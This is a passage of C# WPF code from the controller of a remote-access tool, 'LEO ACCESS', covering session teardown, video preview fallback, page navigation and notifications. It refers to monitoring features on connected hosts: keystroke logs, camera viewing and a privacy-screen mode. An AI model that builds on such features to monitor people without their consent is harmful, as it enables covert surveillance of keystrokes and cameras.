            _moveFlushTimer?.Stop();
            _activePressedMouseButtons.Clear();
            ReleaseViewportMouseCapture();
            _shortcutMonitor?.SetEnabled(false);
            StopInputHeartbeat();
            _loopbackSession = false;
            _loopbackAudioPlaybackMuted = false;
            _loopbackAudioUserOverride = false;
            _activeSessionId = null;
            _adminVm.ActiveRemoteScreenDeviceId = null;
            _hasRenderedWebRtcFrame = false;
            _lastInputDiag = null;
            _lastCaptureDiag = null;
            _videoRenderer.ClearSession();
            _remoteVideoSurfaceInitialized = false;
            RemoteVideoSurface.Width = double.NaN;
            RemoteVideoSurface.Height = double.NaN;
            _lastHostCursor = null;
            HideRemoteCursor();
            UpdateSessionControlButtons(isConnected: false, DevicePermission.None);
            var isRevoked = reason.Contains("revoked", StringComparison.OrdinalIgnoreCase);
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(
                isRevoked ? FriendlyConnectionState.AccessRevoked : FriendlyConnectionState.SessionEnded,
                _activeHostDisplayName,
                isRevoked ? "Host could not be reached." : UserFriendlyErrorMapper.ToFriendlyMessage(reason)));
            ResetDiagnosticsHud($"Session ended ({reason})");
            PreviewMetaText.Text = string.Empty;
            LockFilesForSessionEnd();
            SyncChromeFromViewModel();
        });

        _sessionClient.CapturedFrameReceived += frame => BeginUi(() =>
        {
            var nowUtc = DateTime.UtcNow;

            // Sticky fallback: when realtime video has not produced a frame for 2.5 s the JPEG preview
            // takes over, and it stays on screen until video has produced frames continuously for 2 s.
            // This prevents the two paths from alternating (the source of the visible flicker).
            if (!_previewFallbackActive
                && _hasRenderedWebRtcFrame
                && nowUtc - _lastWebRtcFrameUtc < TimeSpan.FromSeconds(2.5))
            {
                return;
            }
            if (_sessionClient.ActiveSessionId is not Guid activeId || frame.SessionId != activeId || frame.SessionId != _activeSessionId)
                return;

            var jpegBase64 = frame.JpegBase64;
            _ = Task.Run(() =>
            {
                BitmapImage? bmp = null;
                try
                {
                    var bytes = Convert.FromBase64String(jpegBase64);
                    using var ms = new MemoryStream(bytes);
                    bmp = new BitmapImage();
                    bmp.BeginInit();
                    bmp.CacheOption = BitmapCacheOption.OnLoad;
                    bmp.StreamSource = ms;
                    bmp.EndInit();
                    bmp.Freeze();
                }
                catch
                {
                    return;
                }

                BeginUi(() =>
                {
                    if (_sessionClient.ActiveSessionId is not Guid currentId
                        || currentId != frame.SessionId
                        || _activeSessionId != frame.SessionId)
                    {
                        return;
                    }

                    var firstRenderedFrame = _lastRenderedFrameUtc == DateTime.MinValue;
                    if (!_previewFallbackActive)
                    {
                        _previewFallbackActive = true;
                        _videoResumeSinceUtc = DateTime.MinValue;
                    }

                    _videoRenderer.SubmitPreview(bmp);
                    _lastRenderedFrameUtc = nowUtc;
                    PreviewMetaText.Text = string.Empty;
                    if (firstRenderedFrame)
                    {
                        // The Host preview is a real live picture of the screen. Treat the first
                        // preview frame as a completed connection even when the VP8/WebRTC lane is
                        // still negotiating or stalled, otherwise the Controller waits for a
                        // rendered WebRTC frame and tears down a session that is already usable.
                        UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(
                            FriendlyConnectionState.Connected,
                            _activeHostDisplayName,
                            "Connected via the Host's live screen preview."));
                        ControllerSounds.Play(ControllerSound.HostConnected);
                        UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
                    }
                });
            });
        });
    }

    private void OnWebRtcFrameDecoded(DecodedBgr24Frame frame)
    {
        // Ignore frames still draining from a replaced session; they must not reset the preview
        // hysteresis state or mark the current session as having produced video.
        if (_activeSessionId is not Guid activeId || frame.SessionId != activeId)
            return;

        if (_loopbackSession && !_loopbackAudioPlaybackMuted && !_loopbackAudioUserOverride)
        {
            // Auto-mute only once on a same-PC loopback session. If the user turns
            // Audio on, the next video frame must not immediately mute it again.
            _loopbackAudioPlaybackMuted = true;
            _sessionClient.ActiveWebRtcSession?.SetAudioPlaybackEnabled(false);
        }

        var nowUtc = DateTime.UtcNow;
        _lastWebRtcFrameUtc = nowUtc;

        if (_previewFallbackActive)
        {
            if (_videoResumeSinceUtc == DateTime.MinValue)
                _videoResumeSinceUtc = nowUtc;

            if (nowUtc - _videoResumeSinceUtc < TimeSpan.FromSeconds(2))
                return; // keep the stable preview visible while the video path proves itself

            _previewFallbackActive = false;
            _videoResumeSinceUtc = DateTime.MinValue;
        }

        _lastRenderedFrameUtc = nowUtc;
        _videoRenderer.SubmitFrame(frame);
        // Decoded frames arrive on the media decode thread. Cursor/indicator chrome only
        // needs roughly display-rate updates; coalesce the dispatcher work so a 60fps
        // stream does not queue two UI callbacks per frame.
        if (nowUtc - _lastFrameUiDispatchUtc >= TimeSpan.FromMilliseconds(33))
        {
            _lastFrameUiDispatchUtc = nowUtc;
            BeginUi(UpdateControllerCursorFromCurrentPointer);
            BeginUi(UpdateActiveSessionIndicator);
        }
    }

    internal void HandleDeepLinkTarget(string rawLink)
    {
        if (!DeepLinkService.TryParseTarget(rawLink, out var target))
            return;

        _pendingDeepLinkTarget = target;
        if (!_adminVm.IsSignedIn)
        {
            SetActivityStatus("Sign in to continue to your LEO ACCESS account.");
            return;
        }

        ApplyPendingDeepLinkTarget();
    }

    private void ApplyPendingDeepLinkTarget()
    {
        var target = _pendingDeepLinkTarget;
        if (string.IsNullOrWhiteSpace(target) || !_adminVm.IsSignedIn)
            return;

        _pendingDeepLinkTarget = null;
        var section = target switch
        {
            "wallet" => AdminNavSection.Overview,
            "connections" => AdminNavSection.Sessions,
            "hosts" => AdminNavSection.Devices,
            "support" => _adminVm.IsAdmin ? AdminNavSection.Settings : AdminNavSection.Help,
            _ => AdminNavSection.Profile
        };
        NavigateToSection(section);
        SetActivityStatus("Opened the requested LEO ACCESS page.");
    }

    internal void NavigateToSection(AdminNavSection section, bool fromHistory = false)
    {
        if (!ConfirmDiscardPermissionEdits())
            return;

        if (section == AdminNavSection.Invitations && !_adminVm.CanManageInvitations)
            section = AdminNavSection.Overview;
        else if (section == AdminNavSection.Help && _adminVm.IsAdmin)
            section = AdminNavSection.Settings;
        else if (section is AdminNavSection.Users or AdminNavSection.EmailNotifications or AdminNavSection.EmailConfiguration && !_adminVm.IsAdmin)
            section = AdminNavSection.Overview;

        if (section == AdminNavSection.Gallery && !EnsureFilesUnlocked())
        {
            SetActivityStatus("Files are locked. Enter the four-digit PIN to open them.");
            section = AdminNavSection.Overview;
        }

        if (section == AdminNavSection.Settings)
        {
            // A caller that is opening the Server subpage sets these before navigating.
            // Preserve that intent here; only reset to the Settings home for a normal visit.
            if (!_serverSettingsPageOpen && !_serverMigrationPageOpen)
            {
                _serverSettingsPageOpen = false;
                _serverMigrationPageOpen = false;
            }
        }

        var currentSection = _adminVm.CurrentSection;
        if (!fromHistory && _adminVm.IsSignedIn && currentSection != section)
        {
            _navigationHistory.Push(currentSection);
            if (_navigationHistory.Count > 30)
            {
                var items = _navigationHistory.ToArray();
                _navigationHistory.Clear();
                foreach (var item in items.Take(29).Reverse())
                    _navigationHistory.Push(item);
            }
        }

        if (section != AdminNavSection.LeoAccess)
        {
            // Navigating away keeps the Host session and video alive. Releasing control here also
            // releases every key and mouse button still held on the Host.
            _autoInputPointerInside = false;
            _autoInputBlocked = false;
            _ = StopRemoteControlAsync(sendReleaseAll: true, "Navigated away from the Remote Screen", silent: true);
        }

        ShowTemporaryGlobalError(null);
        NotificationPopup.IsOpen = false;
        NotificationDetailPopup.IsOpen = false;
        if (currentSection != section)
            ResetPageTransientState(currentSection);

        _adminVm.CurrentSection = section;
        UpdateRemoteShortcutScope();

        OverviewView.Visibility = section == AdminNavSection.Overview ? Visibility.Visible : Visibility.Collapsed;
        if (section == AdminNavSection.Overview)
            OverviewView.ScrollToTop();
        if (section == AdminNavSection.Gallery)
        {
            RefreshFilesHostDropdown();
            if (KeylogsSectionPanel.Visibility == Visibility.Visible)
                ApplyKeylogFilter();
            else
                RefreshGallery();
        }
        LeoAccessView.Visibility = section == AdminNavSection.LeoAccess ? Visibility.Visible : Visibility.Collapsed;
        FilesView.Visibility = section == AdminNavSection.Gallery ? Visibility.Visible : Visibility.Collapsed;
        DevicesView.Visibility = section == AdminNavSection.Devices ? Visibility.Visible : Visibility.Collapsed;
        InvitationsView.Visibility = section == AdminNavSection.Invitations ? Visibility.Visible : Visibility.Collapsed;
        UsersView.Visibility = section == AdminNavSection.Users ? Visibility.Visible : Visibility.Collapsed;
        EmailNotificationsView.Visibility = section == AdminNavSection.EmailNotifications ? Visibility.Visible : Visibility.Collapsed;
        EmailConfigurationView.Visibility = section == AdminNavSection.EmailConfiguration ? Visibility.Visible : Visibility.Collapsed;
        SettingsView.Visibility = section == AdminNavSection.Settings ? Visibility.Visible : Visibility.Collapsed;
        if (section != AdminNavSection.Settings && SettingsPageHeadingText is not null)
        {
            _serverSettingsPageOpen = false;
            _serverMigrationPageOpen = false;
            SettingsPageHeadingText.Text = "Settings";
            if (SettingsHomePanel is not null)
                SettingsHomePanel.Visibility = Visibility.Visible;
            if (ServerMigrationSection is not null)
                ServerMigrationSection.Visibility = Visibility.Collapsed;
            if (ServerSettingsSection is not null)
                ServerSettingsSection.Visibility = Visibility.Collapsed;
        }
        if (section == AdminNavSection.Settings)
        {
            SyncFileEncryptionUi();
            if (!_serverSettingsPageOpen && !_serverMigrationPageOpen)
            {
                if (SettingsHomePanel is not null)
                    SettingsHomePanel.Visibility = Visibility.Visible;
                if (ServerSettingsSection is not null)
                    ServerSettingsSection.Visibility = Visibility.Collapsed;
                if (ServerMigrationSection is not null)
                    ServerMigrationSection.Visibility = Visibility.Collapsed;
                if (AdminDiagnosticsCard is not null)
                    AdminDiagnosticsCard.Visibility = _adminVm.IsAdmin ? Visibility.Visible : Visibility.Collapsed;
                if (EmailConfigurationCard is not null)
                    EmailConfigurationCard.Visibility = _adminVm.IsAdmin ? Visibility.Visible : Visibility.Collapsed;
            }
            _ = RefreshTestComputerStatusAsync();
            _ = RefreshStorageDashboardAsync(forceRefresh: false);
        }
        HelpView.Visibility = section == AdminNavSection.Help ? Visibility.Visible : Visibility.Collapsed;
        ProfileView.Visibility = section == AdminNavSection.Profile ? Visibility.Visible : Visibility.Collapsed;

        HighlightNavButton(NavOverviewButton, section == AdminNavSection.Overview);
        HighlightNavButton(NavLeoAccessButton, section == AdminNavSection.LeoAccess);
        HighlightNavButton(NavDevicesButton, section == AdminNavSection.Devices);
        HighlightNavButton(NavInvitationsButton, section == AdminNavSection.Invitations);
        HighlightNavButton(NavGalleryButton, section == AdminNavSection.Gallery);
        HighlightNavButton(NavUsersButton, section == AdminNavSection.Users);
        HighlightNavButton(NavSettingsButton, section is AdminNavSection.Settings or AdminNavSection.Profile or AdminNavSection.EmailConfiguration);
        HighlightNavButton(NavHelpButton, section == AdminNavSection.Help);

        if (section == AdminNavSection.Help)
            HelpDiagnosticsOutputBox.Text = _adminVm.BuildRedactedDiagnosticsReport(GetCurrentAppVersion());
        else if (section == AdminNavSection.EmailNotifications && _adminVm.IsAdmin)
            _ = LoadEmailNotificationsSectionAsync();
        else if (section == AdminNavSection.EmailConfiguration && _adminVm.IsAdmin)
            _ = LoadEmailConfigurationAsync();
        else if (section == AdminNavSection.Profile)
        {
            SyncProfileFields();
            _ = LoadAdminFundingAuditAsync();
        }
    }

    private void GoBackOr(AdminNavSection fallback)
    {
        if (_navigationHistory.Count > 0)
            NavigateBack();
        else
            NavigateToSection(fallback, fromHistory: true);
    }

    internal void ResetPageTransientState(AdminNavSection section, bool clearSelections = true)
    {
        switch (section)
        {
            case AdminNavSection.Overview:
                if (clearSelections)
                {
                    _selectedOverviewInvitationKey = null;
                    _selectedOverviewInvitationIndex = -1;
                    _selectedInvitationId = null;
                    OverviewOnlineDevicesList?.UnselectAll();
                    OverviewPendingList?.UnselectAll();
                    if (OverviewInvitationsList is CenteredDataGrid overviewGrid)
                        overviewGrid.ClearSelectionAndMemory();
                }
                ClearActivationKeyDisplay();
                if (OverviewActivationKeyStatusText is not null)
                    OverviewActivationKeyStatusText.Text = string.Empty;
                break;

            case AdminNavSection.Gallery:
                _galleryHostFilter = null;
                _galleryHostFilterId = null;
                _keylogHostFilter = null;
                _keylogHostFilterId = null;
                RefreshGallery();
                break;

            case AdminNavSection.Devices:
                if (clearSelections)
                {
                    _selectedDeviceId = null;
                    _selectedDeviceIndex = -1;
                    DevicesList?.UnselectAll();
                    RefreshSelectedDeviceDetails();
                }
                break;

            case AdminNavSection.Invitations:
                if (clearSelections
                    && GenerateInvitationButton?.IsEnabled != false
                    && InviteBuildProgressPanel?.Visibility != Visibility.Visible)
                {
                    ClearInvitationPreview();
                    _selectedInvitationId = null;
                    _selectedInvitationKey = null;
                    _selectedInvitationLinkKey = null;
                    _selectedInvitationIsConnection = false;
                    if (InvitationLinksGrid is CenteredDataGrid linksGrid)
                        linksGrid.ClearSelectionAndMemory();
                    ClearInlineFeedback(InvitationLinkStatusText);
                    if (InviteBuildSuccessText is not null)
                        InviteBuildSuccessText.Visibility = Visibility.Collapsed;
                    if (InviteBuildErrorText is not null)
                        InviteBuildErrorText.Visibility = Visibility.Collapsed;
                }
                break;

            case AdminNavSection.Users:
                if (clearSelections)
                {
                    _selectedUserId = null;
                    UsersList?.UnselectAll();
                    SelectedUserHostsList?.UnselectAll();
                    if (AccountDetailsPanel is not null)
                        AccountDetailsPanel.Visibility = Visibility.Collapsed;
                    if (AccountsEmptyText is not null)
                        AccountsEmptyText.Visibility = Visibility.Visible;
                    if (UserActionStatusText is not null)
                        UserActionStatusText.Text = string.Empty;
                    LoadAccountPermissionEditor(null);
                }
                break;

            case AdminNavSection.EmailNotifications:
            case AdminNavSection.EmailConfiguration:
                EmailTemplatesList?.UnselectAll();
                EmailTemplateVariablesList?.UnselectAll();
                EmailDeliveriesList?.UnselectAll();
                if (EmailTemplateTestStatusText is not null)
                    EmailTemplateTestStatusText.Text = string.Empty;
                break;

            case AdminNavSection.Settings:
                ClearInlineFeedback(ServerSettingsStatusText);
                ClearInlineFeedback(ShortcutSettingsStatusText);
                _lastSuccessfulServerTestUrl = null;
                break;

            case AdminNavSection.Profile:
                AdminFundingAuditGrid?.UnselectAll();
                if (QueryFundingButton is not null)
                    QueryFundingButton.IsEnabled = false;
                break;
        }
    }

    private void ResetGalleryAndKeylogSelections()
    {
        GalleryItemsList?.UnselectAll();
        if (GallerySelectionText is not null)
            GallerySelectionText.Text = "Select a gallery file to delete.";
        if (GalleryDeleteButton is not null)
            GalleryDeleteButton.IsEnabled = false;

        KeylogGrid?.UnselectAll();
        if (LoginActivitySelectionText is not null)
            LoginActivitySelectionText.Text = "Select one or more key-log records to delete.";
        if (DeleteLoginEventsButton is not null)
            DeleteLoginEventsButton.IsEnabled = false;
    }

    private bool ConfirmDiscardProfileChanges()
    {
        var currentUsername = _sessionClient.SignedInUsername ?? string.Empty;
        var dirty =
            (!string.IsNullOrWhiteSpace(ProfileUsernameBox.Text)
             && !string.Equals(ProfileUsernameBox.Text.Trim(), currentUsername, StringComparison.OrdinalIgnoreCase))
            || !string.IsNullOrWhiteSpace(ProfileNewEmailBox.Text)
            || !string.IsNullOrWhiteSpace(ProfileEmailPasswordBox.Password)
            || !string.IsNullOrWhiteSpace(ProfileCurrentPasswordBox.Password)
            || !string.IsNullOrWhiteSpace(ProfileNewPasswordBox.Password)
            || !string.IsNullOrWhiteSpace(ProfileConfirmPasswordBox.Password);

        return !dirty || _confirmationService.Confirm(
            "Discard Profile Changes",
            "You have unsaved Profile changes. Leave this page and discard them?",
            isDestructive: true);
    }

    private void NavigateBack()
    {
        if (_navigationHistory.Count == 0)
            return;
        var target = _navigationHistory.Pop();
        NavigateToSection(target, fromHistory: true);
    }

    private static void HighlightNavButton(Button button, bool active)
    {
        if (active)
        {
            button.Background = new LinearGradientBrush(
                (Color)ColorConverter.ConvertFromString("#1769FF"),
                (Color)ColorConverter.ConvertFromString("#00C8FF"),
                0);
            button.Foreground = Brushes.White;
            button.Effect = new System.Windows.Media.Effects.DropShadowEffect
            {
                Color = (Color)ColorConverter.ConvertFromString("#00AFFF"),
                BlurRadius = 18,
                ShadowDepth = 0,
                Opacity = 0.38
            };
        }
        else
        {
            button.Background = Brushes.Transparent;
            button.Foreground = new SolidColorBrush((Color)ColorConverter.ConvertFromString("#BCD8FF"));
            button.Effect = null;
        }
    }

    private enum TopNotificationKind
    {
        Info,
        Success,
        Error
    }

    private Action? _topNotificationPrimaryAction;
    private DispatcherTimer? _topNotificationTimer;
    private bool _topNotificationExpanded;

    private static TopNotificationKind ClassifyStatus(string text)
    {
        if (text.Contains("error", StringComparison.OrdinalIgnoreCase)
            || text.Contains("failed", StringComparison.OrdinalIgnoreCase)
            || text.Contains("could not", StringComparison.OrdinalIgnoreCase)
            || text.Contains("unavailable", StringComparison.OrdinalIgnoreCase)
            || text.Contains("denied", StringComparison.OrdinalIgnoreCase)
            || text.Contains("access to this computer was revoked", StringComparison.OrdinalIgnoreCase))
            return TopNotificationKind.Error;

        if (text.Contains("revoked", StringComparison.OrdinalIgnoreCase)
            && !text.Contains("access to this computer was revoked", StringComparison.OrdinalIgnoreCase))
            return TopNotificationKind.Success;

        if (text.Contains("saved", StringComparison.OrdinalIgnoreCase)
            || text.Contains("success", StringComparison.OrdinalIgnoreCase)
            || text.Contains("created", StringComparison.OrdinalIgnoreCase)
            || text.Contains("copied", StringComparison.OrdinalIgnoreCase)
            || text.Contains("connected", StringComparison.OrdinalIgnoreCase)
            || text.Contains("renamed", StringComparison.OrdinalIgnoreCase)
            || text.Contains("cleaned", StringComparison.OrdinalIgnoreCase)
            || text.Contains("deleted", StringComparison.OrdinalIgnoreCase)
            || text.Contains("updated", StringComparison.OrdinalIgnoreCase))
            return TopNotificationKind.Success;

        return TopNotificationKind.Info;
    }

    private void ShowTopNotification(
        string text,
        TopNotificationKind kind,
        string? primaryLabel = null,
        Action? primaryAction = null,
        bool autoDismiss = true)
    {
        if (TopNotificationBorder is null)
            return;

        _topNotificationTimer?.Stop();
        _topNotificationPrimaryAction = primaryAction;
        _topNotificationExpanded = false;
        TopNotificationText.Text = text;
        TopNotificationText.TextWrapping = TextWrapping.NoWrap;
        TopNotificationText.TextTrimming = TextTrimming.CharacterEllipsis;
        TopNotificationBorder.Cursor = Cursors.Hand;
        TopNotificationBorder.ToolTip = "Click the message to expand it";

        var (background, border, foreground) = kind switch
        {
            TopNotificationKind.Success => ("SuccessBgBrush", "SuccessBorderBrush", "SuccessBrush"),
            TopNotificationKind.Error => ("DangerBgBrush", "DangerBorderBrush", "DangerBrush"),
            _ => ("InfoBgBrush", "InfoBorderBrush", "InfoTextBrush")
        };
        TopNotificationBorder.SetResourceReference(Border.BackgroundProperty, background);
        TopNotificationBorder.SetResourceReference(Border.BorderBrushProperty, border);
        TopNotificationText.SetResourceReference(TextBlock.ForegroundProperty, foreground);

        TopNotificationPrimaryButton.Content = primaryLabel ?? "Continue";
        TopNotificationPrimaryButton.Visibility = primaryAction is null ? Visibility.Collapsed : Visibility.Visible;
        TopNotificationBorder.Visibility = Visibility.Visible;

        if (autoDismiss && primaryAction is null)
        {
            _topNotificationTimer ??= new DispatcherTimer(DispatcherPriority.Background, Dispatcher);
            _topNotificationTimer.Interval = TimeSpan.FromSeconds(kind == TopNotificationKind.Error ? 8 : 4);
            _topNotificationTimer.Tick -= OnTopNotificationTimerTick;
            _topNotificationTimer.Tick += OnTopNotificationTimerTick;
            _topNotificationTimer.Start();
        }
    }

    private void TopNotificationBorder_MouseLeftButtonUp(object sender, MouseButtonEventArgs e)
    {
        if (_topNotificationExpanded || TopNotificationBorder.Visibility != Visibility.Visible)
            return;

        // Long messages start collapsed; one click reveals the full text and cancels the
        // auto-dismiss timer so it stays readable until the user closes or actions it.
        _topNotificationExpanded = true;
        _topNotificationTimer?.Stop();
        TopNotificationText.TextWrapping = TextWrapping.Wrap;
        TopNotificationText.TextTrimming = TextTrimming.None;
        TopNotificationBorder.Cursor = Cursors.Arrow;
        TopNotificationBorder.ToolTip = null;
        e.Handled = true;
    }

    private void OnTopNotificationTimerTick(object? sender, EventArgs e)
    {
        _topNotificationTimer?.Stop();
        if (_topNotificationExpanded)
            return;
        TopNotificationBorder.Visibility = Visibility.Collapsed;
    }

    private void TopNotificationCloseButton_Click(object sender, RoutedEventArgs e)
    {
        _topNotificationTimer?.Stop();
        _topNotificationPrimaryAction = null;
        _topNotificationExpanded = false;
        TopNotificationBorder.Visibility = Visibility.Collapsed;
    }

    private void TopNotificationPrimaryButton_Click(object sender, RoutedEventArgs e)
    {
        var action = _topNotificationPrimaryAction;
        _topNotificationPrimaryAction = null;
        _topNotificationExpanded = false;
        TopNotificationTimerStop();
        TopNotificationBorder.Visibility = Visibility.Collapsed;
        action?.Invoke();
    }

    private void TopNotificationTimerStop() => _topNotificationTimer?.Stop();

    private void SetActivityStatus(string? text)
    {
        var clean = text?.Trim() ?? string.Empty;
        if (string.IsNullOrWhiteSpace(clean))
        {
            _activityToastTimer?.Stop();
            _lastActivityToastText = null;
            ActivityStatusText.Text = string.Empty;
            ActivityFooterBorder.Visibility = Visibility.Collapsed;
            return;
        }

        if (ActivityFooterBorder.Visibility == Visibility.Visible
            && string.Equals(_lastActivityToastText, clean, StringComparison.Ordinal))
        {
            return;
        }

        _lastActivityToastText = clean;
        var kind = ClassifyStatus(clean);
        ActivityStatusText.Text = clean;
        ActivityStatusText.SetResourceReference(TextBlock.ForegroundProperty, kind switch
        {
            TopNotificationKind.Success => "SuccessBrush",
            TopNotificationKind.Error => "DangerBrush",
            _ => "InfoTextBrush"
        });

        // Remote Screen notifications belong at the top of the screen; other pages
        // keep the compact status strip so content does not jump.
        if (_adminVm is not null && _adminVm.CurrentSection == AdminNavSection.LeoAccess)
        {
            ActivityFooterBorder.Visibility = Visibility.Collapsed;
            ShowTopNotification(clean, kind, autoDismiss: true);
            return;
        }

        ActivityFooterBorder.Visibility = Visibility.Visible;
        _activityToastTimer ??= new DispatcherTimer(DispatcherPriority.Background, Dispatcher);
        _activityToastTimer.Stop();
        _activityToastTimer.Interval = SuccessToastDuration;
        _activityToastTimer.Tick -= OnActivityToastTimerTick;
        _activityToastTimer.Tick += OnActivityToastTimerTick;
        _activityToastTimer.Start();
    }

    private void OnActivityToastTimerTick(object? sender, EventArgs e)
    {
        _activityToastTimer?.Stop();
        _lastActivityToastText = null;
        ActivityStatusText.Text = string.Empty;
        ActivityFooterBorder.Visibility = Visibility.Collapsed;
    }

    private enum InlineFeedbackKind
    {
        Success,
        Error,
        NoChange,
        Copied
    }

    private void ShowInlineFeedback(System.Windows.Controls.TextBlock target, string message, InlineFeedbackKind kind)
    {
        target.Text = message;
        target.Foreground = (Brush)FindResource(kind switch
        {
            InlineFeedbackKind.Error => "DangerBrush",
            InlineFeedbackKind.NoChange => "PrimaryBrush",
            _ => "SuccessBrush"
        });
        target.Visibility = Visibility.Visible;

        if (_inlineFeedbackTimers.TryGetValue(target, out var existing))
            existing.Stop();

        var timer = new DispatcherTimer
        {
            Interval = TimeSpan.FromSeconds(kind == InlineFeedbackKind.Error ? 8 : 4)
        };
        timer.Tick += (_, _) =>
        {
            timer.Stop();
            _inlineFeedbackTimers.Remove(target);
            target.Text = string.Empty;
        };
        _inlineFeedbackTimers[target] = timer;
        timer.Start();
    }

    private void ClearInlineFeedback(System.Windows.Controls.TextBlock target)
    {
        if (_inlineFeedbackTimers.TryGetValue(target, out var timer))
        {
            timer.Stop();
            _inlineFeedbackTimers.Remove(target);
        }
        target.Text = string.Empty;
    }

    private void CopyTextWithFeedback(Button button, string text)
    {
        try
        {
            _clipboardService.SetText(text);
            _copyFeedbackTimer?.Stop();
            if (_copyFeedbackButton is not null)
            {
                _copyFeedbackButton.Content = _copyFeedbackOriginalContent;
                if (_copyFeedbackOriginalStyle is not null)
                    _copyFeedbackButton.Style = _copyFeedbackOriginalStyle;
            }

            _copyFeedbackButton = button;
            _copyFeedbackOriginalContent = button.Content;
            _copyFeedbackOriginalStyle = button.Style;
            button.Content = "Copied";
            button.Style = (Style)FindResource("SuccessButtonStyle");
            _copyFeedbackTimer ??= new DispatcherTimer(DispatcherPriority.Background, Dispatcher)
            {
                Interval = TimeSpan.FromSeconds(1.6)
            };
            _copyFeedbackTimer.Stop();
            _copyFeedbackTimer.Tick -= CopyFeedbackTimer_Tick;
            _copyFeedbackTimer.Tick += CopyFeedbackTimer_Tick;
            _copyFeedbackTimer.Start();
            SetActivityStatus("Copied to clipboard.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError($"Could not copy: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}");
        }
    }

    private void CopyFeedbackTimer_Tick(object? sender, EventArgs e)
    {
        _copyFeedbackTimer?.Stop();
        if (_copyFeedbackButton is null)
            return;
        _copyFeedbackButton.Content = _copyFeedbackOriginalContent;
        if (_copyFeedbackOriginalStyle is not null)
            _copyFeedbackButton.Style = _copyFeedbackOriginalStyle;
        _copyFeedbackButton = null;
        _copyFeedbackOriginalContent = null;
        _copyFeedbackOriginalStyle = null;
    }

    private void CopyDiagnosticsButton_Click(object sender, RoutedEventArgs e)
    {
        if (sender is not Button button)
            return;

        var report = _adminVm.BuildRedactedDiagnosticsReport(GetCurrentAppVersion());
        report += Environment.NewLine + Environment.NewLine +
                  "=== Live Controller Context ===" + Environment.NewLine +
                  $"Active session: {_activeSessionId?.ToString() ?? "(none)"}" + Environment.NewLine +
                  $"Host: {_activeHostDisplayName ?? "(none)"}" + Environment.NewLine +
                  $"Backend: {_sessionClient.BackendBaseUrl ?? "(none)"}" + Environment.NewLine +
                  $"Control mode: {_controlMode}" + Environment.NewLine +
                  $"Remote control active: {_remoteControlActive}" + Environment.NewLine +
                  $"Privacy Mode: {_privacyScreenEnabled}" + Environment.NewLine +
                  $"Cameras: {(_activeCameraWindow is { IsVisible: true } ? "open" : "closed")}" + Environment.NewLine +
                  $"Viewport: {RemoteVideoImage.ActualWidth:0}x{RemoteVideoImage.ActualHeight:0}" + Environment.NewLine;
        CopyTextWithFeedback(button, AuditSecretRedactor.Sanitize(report));
    }

    internal void ShowTemporaryGlobalError(string? message)
    {
        var clean = message?.Trim() ?? string.Empty;
        if (string.IsNullOrWhiteSpace(clean))
        {
            _globalErrorToastTimer?.Stop();
            _lastGlobalErrorToastText = null;
            GlobalErrorText.Text = string.Empty;
            GlobalErrorBanner.Visibility = Visibility.Collapsed;
            return;
        }

        if (GlobalErrorBanner.Visibility == Visibility.Visible
            && string.Equals(_lastGlobalErrorToastText, clean, StringComparison.Ordinal))
        {
            return;
        }

        _lastGlobalErrorToastText = clean;
        DiagnosticLogBuffer.RecordError("UI.ErrorBanner", clean);
        GlobalErrorText.Text = clean;
        GlobalErrorBanner.Visibility = Visibility.Visible;

        _globalErrorToastTimer ??= new DispatcherTimer(DispatcherPriority.Background, Dispatcher);
        _globalErrorToastTimer.Stop();
        _globalErrorToastTimer.Interval = ErrorToastDuration;
        _globalErrorToastTimer.Tick -= OnGlobalErrorToastTimerTick;
        _globalErrorToastTimer.Tick += OnGlobalErrorToastTimerTick;
        _globalErrorToastTimer.Start();
    }

    private void OnGlobalErrorToastTimerTick(object? sender, EventArgs e)
    {
        _globalErrorToastTimer?.Stop();
        _lastGlobalErrorToastText = null;
        GlobalErrorText.Text = string.Empty;
        GlobalErrorBanner.Visibility = Visibility.Collapsed;
        _adminVm.DismissError();
    }

    private void ShowTemporaryProfileStatus(string message)
    {
        ProfileActionStatusText.Text = message;
        _profileStatusToastTimer ??= new DispatcherTimer(DispatcherPriority.Background, Dispatcher);
        _profileStatusToastTimer.Stop();
        _profileStatusToastTimer.Interval = SuccessToastDuration;
        _profileStatusToastTimer.Tick -= OnProfileStatusToastTimerTick;
        _profileStatusToastTimer.Tick += OnProfileStatusToastTimerTick;
        _profileStatusToastTimer.Start();
    }

    private void OnProfileStatusToastTimerTick(object? sender, EventArgs e)
    {
        _profileStatusToastTimer?.Stop();
        ProfileActionStatusText.Text = string.Empty;
    }

    private void SyncProfileFields()
    {
        var username = _sessionClient.SignedInUsername ?? string.Empty;
        var email = _sessionClient.SignedInEmail ?? string.Empty;
        var role = _sessionClient.SignedInRole ?? string.Empty;
        ProfileSummaryNameText.Text = string.IsNullOrWhiteSpace(username)
            ? "-"
            : AccountIdentity.DisplayUsername(username);
        ProfileSummaryEmailText.Text = string.IsNullOrWhiteSpace(email) ? "-" : AccountIdentity.DisplayEmail(email);
        var accountId = _sessionClient.SignedInAccountId;
        if (string.IsNullOrWhiteSpace(accountId)
            && _sessionClient.SignedInUserId is Guid selfId
            && _adminVm.AllUsers.FirstOrDefault(u => u.Id == selfId) is { } self)
        {
            accountId = self.AccountId;
        }
        ProfileSummaryAccountIdText.Text = string.IsNullOrWhiteSpace(accountId) ? "-" : accountId;
        var roleDisplay = string.IsNullOrWhiteSpace(role)
            ? "SIGNED OUT"
            : AccountIdentity.DisplayRole(role, _sessionClient.SignedInIsPrimaryAdministrator);
        HeaderRoleCapsuleText.Text = roleDisplay;
        HeaderRoleCapsuleBorder.Background = new SolidColorBrush(RoleCapsuleColor(roleDisplay));

        ProfileSummaryRoleText.Text = roleDisplay;
        ProfileSummaryRoleBorder.Background = new SolidColorBrush(RoleCapsuleColor(roleDisplay));
        ProfileRoleReadOnlyBox.Text = string.IsNullOrWhiteSpace(role)
            ? string.Empty
            : AccountIdentity.DisplayRole(role, _sessionClient.SignedInIsPrimaryAdministrator);
        if (ProfileUsernameBox is not null
            && (string.IsNullOrWhiteSpace(ProfileUsernameBox.Text)
                || !string.Equals(ProfileUsernameBox.Text, username, StringComparison.OrdinalIgnoreCase)))
        {
            ProfileUsernameBox.Text = AccountIdentity.DisplayUsername(username);
        }
    }

    private async Task LoadAdminFundingAuditAsync()
    {
